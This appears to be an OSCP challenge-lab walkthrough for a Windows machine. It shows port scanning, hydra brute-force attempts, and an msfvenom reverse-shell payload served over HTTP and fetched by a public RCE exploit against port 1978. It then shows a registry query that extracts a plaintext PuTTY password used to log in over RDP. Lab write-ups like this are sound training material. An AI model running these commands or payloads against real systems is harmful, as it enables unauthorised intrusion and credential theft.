## Initial Foothold

Port scan
```
PORT     STATE SERVICE       VERSION
21/tcp   open  ftp           Microsoft ftpd
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_Can't get directory listing: TIMEOUT
| ftp-syst: 
|_  SYST: Windows_NT
80/tcp   open  http          Microsoft IIS httpd 10.0
| http-methods: 
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
|_http-favicon: Unknown favicon MD5: 556F31ACD686989B1AFCF382C05846AA
|_http-title: Samuel's Personal Site
135/tcp  open  msrpc?
139/tcp  open  netbios-ssn?
445/tcp  open  microsoft-ds?
1978/tcp open  unisql?
| fingerprint-strings: 
|   GenericLines, NULL: 
|_    system windows 6.2
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info: 
|   Target_Name: OSCP
|   NetBIOS_Domain_Name: OSCP
|   NetBIOS_Computer_Name: OSCP
|   DNS_Domain_Name: oscp
|   DNS_Computer_Name: oscp
|   Product_Version: 10.0.19041
|_  System_Time: 2026-12-04T19:40:17+00:00
5986/tcp open  wsmans?
7680/tcp open  pando-pub?
```
Ports
- 21 (ftp) - passive mode. Nothing gained.
- 135, 445 (smb) - Failed anonymous login
- 80 (web) - feroxbuster but could not dig too deeply
Tried `samuel.haynes, samuel, haynes` as usernames for hydra list against rockyou.txt. Also tried against the same username and against the webpage cewl list. All did not work.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/Hermes]
└─$ hydra -L user.txt -P /usr/share/wordlists/rockyou.txt 192.168.229.145 ftp -V -f -u

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/Hermes]
└─$ hydra -L user.txt -P cewl1.txt 192.168.229.145 ftp -V -f -u 

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/Hermes]
└─$ hydra -L user.txt -e nsr 192.168.229.145 ftp -V -f -u 
```

See port 1978. Did not respond to curl but searched online and there is an RCE for it.
https://www.exploit-db.com/exploits/49601
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/Hermes]
└─$ msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.190 LPORT=1978 f exe -o reverse.exe
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/Hermes]
└─$ python -m http.server 80     

# On another terminal
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/Hermes]
└─$ penelope -p 1978

# On another terminal
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPA/Hermes]
└─$ python2 49601.py 192.168.229.145 192.168.45.190 reverse2.exe
[+] 3..2..1..
[+] *Super fast hacker typing*
[+] Retrieving payload
[+] Done! Check Your Listener?
```




## Privesc

```
C:\WINDOWS\system32>whoami /all
whoami /all

USER INFORMATION
----------------

User Name   SID                                         
=========== ============================================
oscp\offsec S-1-5-21-1142370453-79153524-2797771110-1002


GROUP INFORMATION
-----------------

Group Name                             Type             SID          Attributes                                        
====================================== ================ ============ ==================================================
Everyone                               Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                          Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\INTERACTIVE               Well-known group S-1-5-4      Mandatory group, Enabled by default, Enabled group
CONSOLE LOGON                          Well-known group S-1-2-1      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users       Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization         Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Local account             Well-known group S-1-5-113    Mandatory group, Enabled by default, Enabled group
LOCAL                                  Well-known group S-1-2-0      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication       Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level Label            S-1-16-8192                                                    


PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                          State   
============================= ==================================== ========
SeShutdownPrivilege           Shut down the system                 Disabled
SeChangeNotifyPrivilege       Bypass traverse checking             Enabled 
SeUndockPrivilege             Remove computer from docking station Disabled
SeIncreaseWorkingSetPrivilege Increase a process working set       Disabled
SeTimeZonePrivilege           Change the time zone                 Disabled


C:\WINDOWS\system32>
```


```
PS C:\Windows\Temp> Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*' | select displayname

displayname                                                   
-----------                                                   
                                                              
                                                              
QEMU guest agent                                              
PuTTY release 0.76 (64-bit)                                   
Red Hat QXL controller                                        
VMware Tools                                                  
Microsoft Visual C++ 2019 X64 Minimum Runtime - 14.24.28127   
Microsoft Visual C++ 2019 X64 Additional Runtime - 14.24.28127
Microsoft Update Health Tools                                 
Update for Windows 10 for x64-based Systems (KB5001716)       
Virtio-win-driver-installer                                   
Cloudbase-Init 1.1.6                                          
Spice Agent 0.10.0-5 (64-bit)         
```

Found PUTTY has installed at `C:\Program Files` on this machine. PUTTY stores user credentials in plain text in windows registry, and we got the user `zachary`'s password
https://github.com/redcanaryco/atomic-red-team/blob/master/atomics/T1552.002/T1552.002.md

```
PS C:\Windows\Temp> reg query HKCU\Software\SimonTatham\PuTTY\Sessions /t REG_SZ /s
reg query HKCU\Software\SimonTatham\PuTTY\Sessions /t REG_SZ /s

HKEY_CURRENT_USER\Software\SimonTatham\PuTTY\Sessions
    zachary    REG_SZ    "&('C:\Program Files\PuTTY\plink.exe') -pw 'Th3R@tC@tch3r' zachary@10.51.21.12 'df -h'"

End of search: 1 match(es) found.
```

`zachary:Th3R@tC@tch3r`

Connect with `zachary:Th3R@tC@tch3r` on xfreerdp
```
xfreerdp /v:192.168.229.145 /u:zachary /p:'Th3R@tC@tch3r' /dynamic-resolution /cert:ignore
```

zachary has access to administrator using the GUI.